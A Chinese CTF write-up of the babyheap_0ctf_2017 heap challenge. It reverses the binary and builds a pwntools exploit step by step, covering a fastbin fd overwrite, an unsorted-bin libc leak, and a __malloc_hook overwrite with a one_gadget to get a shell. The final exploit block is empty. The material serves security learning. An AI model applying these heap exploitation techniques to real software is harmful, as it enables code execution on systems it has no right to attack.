

- [[#反汇编程序（IDA）|反汇编程序（IDA）]]
	- [[#反汇编程序（IDA）#allocate函数|allocate函数]]
	- [[#反汇编程序（IDA）#Fill函数|Fill函数]]
	- [[#反汇编程序（IDA）#Free函数|Free函数]]
	- [[#反汇编程序（IDA）#Dump|Dump]]
- [[#利用思路分析|利用思路分析]]
	- [[#利用思路分析#整理关键点：|整理关键点：]]
	- [[#利用思路分析#锁定方向：堆利用泄露信息|锁定方向：堆利用泄露信息]]
		- [[#锁定方向：堆利用泄露信息#方法有：|方法有：]]
			- [[#方法有：#一、基础原生泄露：|一、基础原生泄露：]]
			- [[#方法有：#二、glibc机制利用泄露|二、glibc机制利用泄露]]
			- [[#方法有：#三、格式化 & 结构体泄露|三、格式化 & 结构体泄露]]
			- [[#方法有：#四、特殊场景泄露|四、特殊场景泄露]]
		- [[#锁定方向：堆利用泄露信息#核心泄露目标|核心泄露目标]]
	- [[#利用思路分析#锁定突破点：Unsorted Bin Leak|锁定突破点：Unsorted Bin Leak]]
		- [[#锁定突破点：Unsorted Bin Leak#UBL（无排序箱泄露）概念解释|UBL（无排序箱泄露）概念解释]]
			- [[#UBL（无排序箱泄露）概念解释#全称及含义：|全称及含义：]]
			- [[#UBL（无排序箱泄露）概念解释#原理（极简）：|原理（极简）：]]
			- [[#UBL（无排序箱泄露）概念解释#三、典型利用场景|三、典型利用场景]]
			- [[#UBL（无排序箱泄露）概念解释#四、和其他泄露的区别|四、和其他泄露的区别]]
			- [[#UBL（无排序箱泄露）概念解释#能实现的关键：|能实现的关键：]]
			- [[#UBL（无排序箱泄露）概念解释#对于本题：|对于本题：]]
			- [[#UBL（无排序箱泄露）概念解释#双重释放攻击 Double Free 极简解释|双重释放攻击 Double Free 极简解释]]
				- [[#双重释放攻击 Double Free 极简解释#核心定义|核心定义]]
				- [[#双重释放攻击 Double Free 极简解释#底层原理（x64 glibc）|底层原理（x64 glibc）]]
				- [[#双重释放攻击 Double Free 极简解释#能造成什么效果|能造成什么效果]]
				- [[#双重释放攻击 Double Free 极简解释#为什么能成功|为什么能成功]]
				- [[#双重释放攻击 Double Free 极简解释#防护点|防护点]]
- [[#Poc构造|Poc构造]]
	- [[#Poc构造#先把程序中的四个选项用python封装一下|先把程序中的四个选项用python封装一下]]
	- [[#Poc构造#接着申请 5 个 chunk|接着申请 5 个 chunk]]
	- [[#Poc构造#free chunk1、2|free chunk1、2]]
	- [[#Poc构造#通过堆溢出修改fd指针|通过堆溢出修改fd指针]]
	- [[#Poc构造#再次动态申请chunk4|再次动态申请chunk4]]
	- [[#Poc构造#free chunk4 to Unsorted Bin  泄露预处理|free chunk4 to Unsorted Bin  泄露预处理]]
- [[#Libc基址的计算|Libc基址的计算]]
	- [[#Libc基址的计算#（1）泄露的fd所指向的地址与main_arena的偏移量|（1）泄露的fd所指向的地址与main_arena的偏移量]]
	- [[#Libc基址的计算#（2）main_arena与libc基址的偏移量|（2）main_arena与libc基址的偏移量]]
	- [[#Libc基址的计算#（3）本步骤的payload|（3）本步骤的payload]]
	- [[#Libc基址的计算#8、__malloc_hook|8、__malloc_hook]]
	- [[#Libc基址的计算#9、getshell|9、getshell]]
- [[#六、本题学习资料推荐|六、本题学习资料推荐]]
- [[#exp：|exp：]]




# 反汇编程序（IDA）

>[!TIP]
>这里看到汇编代码比较多，为了快速理解程序大致逻辑，可以采用 **边运行程序边看代码**  的方式

- 原反汇编没有函数名，不过可以适当自己外推

![Pasted image 20260429181442.png](<../pictures/Pasted image 20260429181442.png>)

- 其中 input_longint 的作用是 一个个将缓冲区的输入读入某个指定位置，再将该输入进行 atol 转型成 long int 类型的数据，因此将其命名为 input_longint

- v4 来自的函数是 ：

![Pasted image 20260429181706.png](<../pictures/Pasted image 20260429181706.png>)

- v4 也就是 &addr\[v3]，而addr来自mmap（mmap用于动态申请一片空间，且能设置对该空间的权限），这里也就是 开辟一片空间 ，然后把这个空间返还给 v4，后续各种堆相关操作都是基于这个空间上进行的

## allocate函数

![Pasted image 20260429181956.png](<../pictures/Pasted image 20260429181956.png>)

- 这里首先是让用户输入 动态 申请的空间的大小，并且最大只能申请4096，然后一开始的 `if ( !*(_DWORD *)(24LL * i + a1) )`  是用来判断这个堆块是否为空的，为空就进行分配。最后会打印出申请的堆块的索引

这里的空白位置三个 8 字节会被如下布置：
![Pasted image 20260429182655.png](<../pictures/Pasted image 20260429182655.png>)


---



## Fill函数

![Pasted image 20260429182904.png](<../pictures/Pasted image 20260429182904.png>)

- 这个result的范围得小于15，然后程序会把result定位到对应堆块的地址处（24LL即24字节）（整个程序有自己的一套索引系统），并判断如果这个堆块处于被分配状态（第一个8字节处为1）时，开始向用户寻求数据并进行读取，这里的sub_11B2大概率也是一个用户将read函数进行打包做的一个适配读取函数。

![Pasted image 20260429183443.png](<../pictures/Pasted image 20260429183443.png>)

- 这个sub_11B2读取的长度是用户指定好的长度，这里存在   **堆溢出**

---






## Free函数

![Pasted image 20260429183609.png](<../pictures/Pasted image 20260429183609.png>)

- 这里也就是把chunk释放，只不过对本程序的自定义堆块做了适配

---





## Dump

![Pasted image 20260429183713.png](<../pictures/Pasted image 20260429183713.png>)

- 这里的 sub_130F 也是对write做了适配，然后大概就是输出一个chunk data 部分的内容

---







# 利用思路分析

## 整理关键点：

- 存在堆溢出
- 存在读内容（泄露）
- 保护措施全开


## 锁定方向：堆利用泄露信息

### 方法有：

#### 一、基础原生泄露：
- UAF 泄露（释放堆块后未置空指针，仍可读写，泄露**fd/bk 指针、heap 基址、libc 地址**。）
- UAF 重叠泄露 （恶意块与空闲块重叠，读取空闲块的**链表指针**泄 heap/libc。）
- 堆溢出泄露（堆块边界溢出，覆盖到相邻块，读取相邻块**metadata、指针**泄地址。）
- 越界读（OOB Read）（数组 / 堆缓冲区越界读取后面的**chunk 头、链表指针、libc got**。）

#### 二、glibc机制利用泄露
- tcache链表泄露（泄露 tcache 单链表中的 next 指针，泄**heap 基址**；配合 unsorted_bin 泄 libc。）
- unsorted_bin 泄露（unsorted_bin 块的 fd/bk 指向**main_arena**，可直接泄露**libc 基址**（最常用）。）
- smallbin / largebin 泄露（bin 内块指针关联 main_arena，读 fd/bk 泄 libc。）
- libc stdout / stdin 结构体泄露（泄露 IO_FILE 结构体链，间接泄 libc、程序基址。）

#### 三、格式化 & 结构体泄露
- fmt
- IO_FILE劫持前置泄露（伪造 / 覆写 IO 结构体前，先通过堆布局泄露**vtable、libc 地址**。）

#### 四、特殊场景泄露
- 堆风水 + 部分覆盖（部分覆盖 chunk 低位字节，绕过 ASLR，泄露高位基址。）
- Shrink / Expand Chunk 泄露（收缩 / 扩展堆块造成相邻块 metadata 暴露，读指针泄露。）
- House 系列衍生泄露（House of Orange、House of Embezzlement 等利用堆布局泄露 libc/heap。）

### 核心泄露目标

- 泄 **Heap 基址** → 打通堆任意读写
- 泄 **Libc 基址** → 劫持 got、system、onegadget
- 泄 **程序基址** → 绕过 PIE




## 锁定突破点：Unsorted Bin Leak

### UBL（无排序箱泄露）概念解释

#### 全称及含义：

- glibc 堆利用中最经典、最常用的一种信息泄露手法
- 作用：利用 **unsorted_bin** 里 chunk 的 **fd/bk 指针指向 main_arena（libc 内部结构）**，从而**直接泄露出 libc 基址**，绕过 ASLR。

#### 原理（极简）：

1. 释放一个不属于 fastbin 大小的 chunk → 进入 **unsorted_bin**。
2. unsorted_bin 是双向链表，空闲 chunk 的：
    
    - `fd` → 指向 main_arena（libc 里）
    - `bk` → 指向 main_arena（libc 里）
    
3. 若能**读这个已释放 chunk 的内容**（UAF / 越界读），就能读出 main_arena 地址 → 减去偏移得到 **libc 基址**。


#### 三、典型利用场景

- 有 **UAF（释放后重用）**，能读已释放 chunk
- 有 **堆溢出 / OOB Read**，能读到相邻空闲 chunk
- 无 PIE/ASLR 时更简单，有保护时靠 UBL 泄 libc 后再打

#### 四、和其他泄露的区别

- **UBL**：泄 **libc 基址**（最关键）
- **tcache leak**：泄 **heap 基址**
- **fastbin leak**：泄 **heap 地址**（低位）


#### 能实现的关键：

- 是否存在两个及以上的指针指向同一个chunk
- 是否存在chunk的fd、bk指针信息读取的方式


#### 对于本题：

很明显:

- 虽然不能Double Free（因为`free`函数之前存在检查（前8字节部分的值是否为1）），但是由于本题存在堆溢出，基本可以玩转Fast Bin里面的攻击手段，因此，可以通过伪造Fast Bin序列（将未被free的目标chunk放入bin序列，接着再申请chunk，即完成双指）来实现chunk的双指  
    -Dump函数完美满足第二个条件

既然能实现Unsorted Bin Leak，即能完成libc基址的泄露

我们上面提到过“玩转Fast Bin里面的攻击手段”，很容易想到House Of Spirit，即任意写

got劫持被ban了（Full RELRO），那么劫持__malloc_hook成onegadget就好了

---




#### 双重释放攻击 Double Free 极简解释

##### 核心定义

**Double Free**：**同一块堆内存被连续两次调用 free 释放**，且没有做指针置空校验，利用 glibc bin 链表机制造成恶意分配、任意地址分配、代码执行。

##### 底层原理（x64 glibc）

1. 正常逻辑：一块内存**只能 free 一次**，释放后进入对应 bin 链表。
2. 双重释放：**同一 chunk 连续 free 两次**
    
    - 第一次 free：进入 tcache /fastbin
    - 第二次再 free 同一个 chunk：
        
        glibc 若校验不严，会**把同一块 chunk 再次加入链表**
    - 结果：链表里**存在重复的同一块堆块**
    

##### 能造成什么效果

1. **重复分配**
    
    后续 malloc 可以**两次拿到完全相同的堆块**，一个修改内容，另一个就能泄露数据。
2. **伪造链表、地址劫持**
    
    利用重复 chunk 篡改 next 指针，**分配到任意地址**（如 got 表、栈、IO_FILE 结构体）。
3. 配合 UAF、堆溢出，直接拿下程序权限。

##### 为什么能成功

- 程序代码**没有 free 后置空指针**
- 缺少重复释放校验
- 老版本 glibc tcache/fastbin 对重复 chunk 检测不严

##### 防护点

1. free 后立刻把指针设为 NULL
2. 业务层加标记，防止同一块内存重复释放
3. 新版 glibc 加强了 double free 检测，但仍有绕过手法

一句话总结：**同一块堆内存被 free 两次，让堆链表出现重复块，从而实现任意分配和劫持**。

---






# Poc构造

首先，我们先确定chunk的数目：

- House Of Spirit等Fast Bin利用都需要使Fast Bin中至少有两个chunk(chunk1,chunk2)
- 本题的双指需要在Fast Bin中有两个chunk的前提下，再要一个未被free的chunk(chunk4)
- 为了使得堆溢出更加灵活实用，我们在第一条提到的两个chunk前再加一个chunk(chunk0)，再第二条提到的一个chunk前再加一个chunk(chunk3)

![Pasted image 20260429185406.png](<../pictures/Pasted image 20260429185406.png>)

## 先把程序中的四个选项用python封装一下

```python
from pwn import *

exe = ELF("./pwn_patched") 
libc = ELF("./libc-2.23.so") 
ld = ELF("./ld-2.23.so") 

context.binary = exe 
context(arch="amd64",os="linux",log_level="debug") 

def conn(): 
	if args.LOCAL: 
		r = process([exe.path]) 
	if args.DEBUG: 
		gdb.attach(r) 
	else:
		r = remote("node5.buuoj.cn",26330) 
	return r 

def allocate(p,size): 
	p.sendlineafter(b'Command: ',b"1") 
	p.sendlineafter(b'Size: ',str(size)) # 输入的内容（content）部分需要是字节类型 
	
def fill(p,index,content): 
	p.sendlineafter(b'Command: ',b"2") 
	p.sendlineafter(b'Index: ',str(index))
	p.sendlineafter(b'Size: ',str(len(content))) 
	p.sendlineafter(b'Content: ',content) 

def free(p,index): 
	p.sendlineafter(b'Command: ',b"3") 
	p.sendlineafter(b'Index: ',str(index)) 

def dump(p,index):
	p.sendlineafter(b'Command: ',b"4") 
	p.sendlineafter(b'Index: ',str(index)) 
	
def main(): 
	p = conn() 
	p.interactive() 

if __name__ == "__main__":
	main()
```


## 接着申请 5 个 chunk

```python
allocate(p,0x10) # chunk 0 
allocate(p,0x10) # chunk 1 
allocate(p,0x10) # chunk 2 
allocate(p,0x10) # chunk 3 
allocate(p,0x80) # chunk 4
```

关于大小的选择：

- chunk0、3仅用于堆溢出，大小其实无所谓，只是尽量对齐
- chunk1、2需要放入Fast Bin，不能过大，也尽量满足对齐
- chunk4，最终需要放入unsorted bin，需要满足“释放（free）的chunk大小不属于fast bin，并且该chunk不和top chunk紧邻”，先满足前半句（64位Fast Bin中能存放的默认最大值为(64 * SIZE_SZ / 4) = (64 * 8 / 4) = 128B = 0x80，但是我们是申请0x80，也就意味着size的大小为0x90>0x80即不满足Fast Bin），后半句后续再处理





## free chunk1、2

>[!TIP]
>这一步是实现双指，为此需要让两个chunk先进入fast bin

```python
free(p,1)
free(p,2)
```

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./pwn_patched")
libc = ELF("./libc-2.23.so")
ld = ELF("./ld-2.23.so")

context.binary = exe
context(arch="amd64",os="linux",log_level="debug")


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("node5.buuoj.cn",26330)

    return r

def allocate(p,size):
    p.sendlineafter(b'Command: ',b"1")
    p.sendlineafter(b'Size: ',str(size))

# 输入的内容（content）部分需要是字节类型
def fill(p,index,content):
    p.sendlineafter(b'Command: ',b"2")
    p.sendlineafter(b'Index: ',str(index))
    p.sendlineafter(b'Size: ',str(len(content)))
    p.sendlineafter(b'Content: ',content)

def free(p,index):
    p.sendlineafter(b'Command: ',b"3")
    p.sendlineafter(b'Index: ',str(index))

def dump(p,index):
    p.sendlineafter(b'Command: ',b"4")
    p.sendlineafter(b'Index: ',str(index))

def main():
    p = conn()

    gdb_script = f'''
    '''

    allocate(p,0x10) # chunk 0 
    allocate(p,0x10) # chunk 1
    allocate(p,0x10) # chunk 2
    allocate(p,0x10) # chunk 3
    allocate(p,0x80) # chunk 4

    free(p,1)
    free(p,2)

    gdb.attach(p,gdbscript = gdb_script)
    pause()

    p.interactive()


if __name__ == "__main__":
    main()
```

这里可以先动态调试一下，看看情况是否符合预期：

```text
gdb指令：heap
```

![Pasted image 20260430123522.png](<../pictures/Pasted image 20260430123522.png>)

能看出，fastbin中以及有两个chunk了，且根据 fd指针 单链表情况如下：

[[babyheap_0ctf_2017  -  自己额外的探索#关于第一个fastbin的查看以及相关额外测试]]

![Pasted image 20260430123605.png](<../pictures/Pasted image 20260430123605.png>)


---







## 通过堆溢出修改fd指针

在上面的动态调试中查看溢出需要填充什么数据，这里chunk0用于溢出，从这里开始查看：

![Pasted image 20260430123740.png](<../pictures/Pasted image 20260430123740.png>)

很明显：

- 写入位置在0x6042af3ac010
- 需要被覆盖的fd指针在0x6042af3ac050

我们在覆盖的同时，尽量不要动不需要动的信息

换言之就是尽量保持原样


所以这里的payload是：

[[babyheap_0ctf_2017  -  自己额外的探索#堆结构]]

```python
payload = p64(0)*3
payload += p64(0x21)
payload += p64(0)*3
payload += p64(0x21)    # 这里是保证不修改其他信息，只是覆盖fd即可
payload += p8(0x80)
fill(p,0,payload)
```

最后的p8(0x80)的原因是：

![Pasted image 20260430123930.png](<../pictures/Pasted image 20260430123930.png>)

[[babyheap_0ctf_2017  -  自己额外的探索#p8，低地址一字节]]

继续动态调试，可以发现fd已被修改：

![Pasted image 20260430124145.png](<../pictures/Pasted image 20260430124145.png>)


![Pasted image 20260430124150.png](<../pictures/Pasted image 20260430124150.png>)

此时chunk4虽然没有被free，但已经存在于bin中，若此时在此申请chunk，根据程序Allocate的功能，又会出现一个指向chunk4的结构，也就是完成了双指

---








## 再次动态申请chunk4

在申请之前，有两个问题：

- Fast Bin符合LIFO，即**后进先出**，那么先出的就是chunk2而非chunk4，因此我们需要Allocate两次
- malloc的检查

malloc的检查什么意思呢？

我们知道，在Fast Bins中，每个Fast Bin里面的chunk的大小都是一致的

换言之，**原先chunk1的size大小是0x21**（1是三位flag，不会计入实际大小，因此该chunk的大小为0x20），那么chunk1就会被存储在chunk大小都为0x20的Fast bin中

那当我们**再次malloc一个0x10大小的chunk**的时候（malloc指定的大小是不含chunk header的（占0x10）），就会去chunk大小都为0x20的Fast bin中去查找，但是此时找到一个大小为0x90的chunk，malloc就会检查出异常，因而程序终止

[[babyheap_0ctf_2017  -  自己额外的探索#申请 5 个堆块后的堆布局：]]

因此，**我们在申请之前，再通过堆溢出**（这次通过chunk3来，因为近），修改chunk4的**size字段，将其修改为0x21**，从而绕过判断：

```python
payload = p64(0)*3
payload += p8(0x21)
fill(p,3,payload)

allocate(p,0x10) # index1指向chunk2
allocate(p,0x10) # index2指向chunk4，由于chunk4并非常规free，还有原本的index4也指向chunk4
```

此时就实现了双指

[[babyheap_0ctf_2017  -  自己额外的探索#堆分配、UAF与堆重叠、索引重叠前期工作解释]]

![Pasted image 20260430124320.png](<../pictures/Pasted image 20260430124320.png>)


同样，动态调试验证一下：

这里有个问题，就是我们之前提到的开辟的空白空间v4是不确定位置的

但是若要看到双指，就需要去v4空间才能看到

我们同样在动态调试界面，查看一下虚拟内存映射


![Pasted image 20260430124337.png](<../pictures/Pasted image 20260430124337.png>)


我们知道，通过mmap动态申请的内存具有特点：

- 大小0x1000字节（`mmap(addr, 0x1000uLL……`）
- 该空间不会被内核标记为heap，而是会与现有内存空间“粘”在一起

因此，我们运行两次动态调试代码，并都使用`vmmap`命令查看内存映射空间



![Pasted image 20260430124348.png](<../pictures/Pasted image 20260430124348.png>)


发现有明显变化的在上面部分，我们可以一点一点地查看
[[babyheap_0ctf_2017  -  自己额外的探索#自己查看vmmap的结果]]

直到发现：

![Pasted image 20260430124358.png](<../pictures/Pasted image 20260430124358.png>)


1不就是标记吗？0x10不就是大小吗？

没错，这里就是存放chunk信息的地方

而且可以看到，index2和index4所对应的chunk是同一个，都是chunk4


![Pasted image 20260430124414.png](<../pictures/Pasted image 20260430124414.png>)


---







## free chunk4 to Unsorted Bin  泄露预处理

接下来就是泄露的预处理部分了，即先让chunk4进入Unsorted Bin

之前也提到过，要让其进入Unsorted Bin需要满足两个条件：

- 释放（free）的chunk大小不属于fast bin的范围
- 该chunk不和top chunk紧邻时

关于第一条，**我们只需要将其大小改回去**（0x21 -> 0x91），然后free即可

关于第二条，**由于chunk4是最晚申请的，他就挨着top chunk**，我们也可以通过动态调试来验证这一点

![Pasted image 20260430180234.png](<../pictures/Pasted image 20260430180234.png>)

很明显，0x……090 + 0x90 = 0x……110，他们就是挨着的

为了满足条件二，我们可以再申请一个chunk5，让chunk4与top chunk分开

于是payload：

```python
# 大小改回去
    payload = p64(0) * 3
    payload += p64(0x91)
    fill(p,3,payload)

    '''
    由于chunk4接近top chunk
    为了能让其顺利进入unsorted bin，先申请一个chunk5，让chunk4与top chunk分开
    '''
    allocate(p,0x80)

    # chunk4被放入unsorted bin
    free(p,4)
```

这里的0x91是 0x80（存储体积）+ 0x8 + 0x8 + 0x1（标志位）

动态调试看看效果：

![Pasted image 20260430180310.png](<../pictures/Pasted image 20260430180310.png>)

chunk4成功进入unsortedbin，且出现特征：“**如果usorted bin中只有一个bin ，那么它的fd和bk指针会指向同一个地址，就是unsorted bin链表的头部**”











# Libc基址的计算

计算libc基址，我们需要知道以下知识点：

- “`small bins`, `large bins`, `unsorted bin`**统一存放在`malloc_state`**这个结构体中的一个数组中”
- **`malloc_state`是属于`main_arena`**的
- **`main_arena`是一个全局变量，位于`libc`的数据段**

因此，如果我们知道上述情况中的**fd指针/bk指针**所指向的地址，那我们也就相当于知道了main_arena的基址（根据固定的偏移量），也就是知道了libc的基址（根据固定的偏移量）


![Pasted image 20260430180341.png](<../pictures/Pasted image 20260430180341.png>)


很明显，接下来我们要做的就是偏移量的确定

## （1）泄露的fd所指向的地址与main_arena的偏移量

之前动态调试我们知道了fd指向的地址是0x751a6fd8eb78

![Pasted image 20260430182123.png](<../pictures/Pasted image 20260430182123.png>)

通过命令：x/gx 0x751a6fd8eb78

![Pasted image 20260430181445.png](<../pictures/Pasted image 20260430181445.png>)

可以看到，虽然我们使用的是查看内存中存储的数据的命令，但是在显示结果的同时，pwndbg插件还自动帮我们计算出来了该地址（我们访问的内存地址）与main_arena基址之间的差值

差值为88即0x58



## （2）main_arena与libc基址的偏移量

pwntools提供了便捷的方法：

```python
from pwn import *
main_arena_offset = libc.symbols['main_arena']
```


## （3）本步骤的payload

```python
offset_unsortedbin = 0x58
offset_main_arena = libc.symbols['main_arena']

dump(p,2) # 泄露fd的值，这也是双指的最终目的

p.recvline(2)

leak_bin1 = u64(p.recv(8)) # 接收泄露数据

print(hex(leak_bin1))

libc_base = leak_bin1 - offset_unsortedbin - offset_main_arena

print(f'leaked_libc_base : {hex(int(libc_base))}')
```

我们此时直接运行Poc，看一下效果：

![Pasted image 20260430181557.png](<../pictures/Pasted image 20260430181557.png>)

可以看到libc的地址计算出来了，并且是一个页对齐的地址，很符合一个libc基址的样子




## 8、__malloc_hook

目标：修改__malloc_hook为one_gadget的地址  
手段：House Of Spirit

因此，我们需要再次在Fast Bin中放入chunk，然后修改fd指针完成链接的重定向

关键点来了，我们上面讲过：

- 同一链接下的chunk的大小相同
- malloc会检查bin中的数据大小

我们最终的目的是在__malloc_hook附近创建chunk然后写入数据，实现任意地址写入

而实现任意地址写入的方法就是修改链条的指向（指向__malloc_hook附近的那块地址，作为伪chunk）

因此，我们需要通过__malloc_hook附近的伪size字段的大小来决定我们需要申请的chunk的大小是多少

> 这里很绕，大家可以多理解理解  
> 是在理解不了的可以看看最终的Poc组成，想想“为什么这么做？”这个问题

通过动态调试观察__malloc_hook附近是否有作为伪chunk的好地方

![Pasted image 20260430181629.png](<../pictures/Pasted image 20260430181629.png>)

发现有连续的8字节可以作为我们的伪chunk的size，精确定位一下：

![Pasted image 20260430181648.png](<../pictures/Pasted image 20260430181648.png>)

红线划着的地址就是伪chunk的地址，伪size就是0x7a了

> 注意，伪size的大小可能会变化，大家根据自己的实际情况来

但是本题是有ALSR、PIE的，因此该地址最好与泄露出来的libc地址进行联系，即算差值

`vmmap`查看内存映射

![Pasted image 20260430181658.png](<../pictures/Pasted image 20260430181658.png>)

确定libc基址是0x7a01d628a000

计算差值：

![Pasted image 20260430181710.png](<../pictures/Pasted image 20260430181710.png>)

差值就是0x3c4aed

此时，我们也可以确定要放入fastbin中chunk的大小了，就是0x70（即`Allocate(0x60)`）

> 为什么0x70就可以呢，0x70也不等于0x7a啊？  
> 因为malloc检查的是大致的范围并不是精确范围


于是，我们可以构造payload：

    # chunk入fastbin
    allocate(p,0x60)
    free(p,4)

    # 修改fd指针，这里不需要用到堆溢出来修改，因为我们已经完成了双指，index2还指着呢
    payload = p64(libc_base+0x3c4aed)
    fill(p,2,payload)

    # 申请伪chunk
    allocate(p,0x60)
    allocate(p,0x60)

    # 在伪chunk中写入数据
    payload = p8(0)*3
    payload += p64(0)*2
    payload += p64(libc_base+0x4526a) # one_gadget的地址
    fill(p,6,payload)

补充一下伪chunk写入数据的部分的相关分析：

我们写入数据的地方在0x7a01d664eafd

[![image](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175550629-677032711.png)](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175550629-677032711.png)

__malloc_hook的地方在：0x7a01d664eb10

[![image](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175715731-1098185516.png)](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175715731-1098185516.png)

他们之间的差值为：0x13，即19

[![image](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175757174-764491232.png)](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924175757174-764491232.png)

那么我们的padding就是0x13，即对应payload：

    payload = p8(0)*3
    payload += p64(0)*2

接着就是写入one_gadget的地址到__malloc_hook的位子了，对应：

    payload += p64(libc_base+0x4526a) # one_gadget的地址

one_gadget的寻找:

[![image](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924180023103-1876487706.png)](https://img2024.cnblogs.com/blog/3622178/202509/3622178-20250924180023103-1876487706.png)

尝试几个后，还是libc_base+0x4526a这个one_gadget靠谱

## 9、getshell

再次调用malloc

allocate(p,255)

就会执行one_gadget，即getshell





# 六、本题学习资料推荐

本题涉及到的知识点很多

而且如果大家是顺着刷BUUCTF-Pwn题目的，这个应该是大家遇到的第一个堆类型的Pwn

从栈到堆是一个很大的跨越，需要学习堆的相关知识（比如数据结构）

没有基础知识的支撑是做不出这题的，所以推荐大家先去ctf-wiki上学习一下堆的基础知识

再结合本文章来pwn掉这道题！

> 记住，慢慢来，你终会理解并解决这道题的！








# exp：

```python

```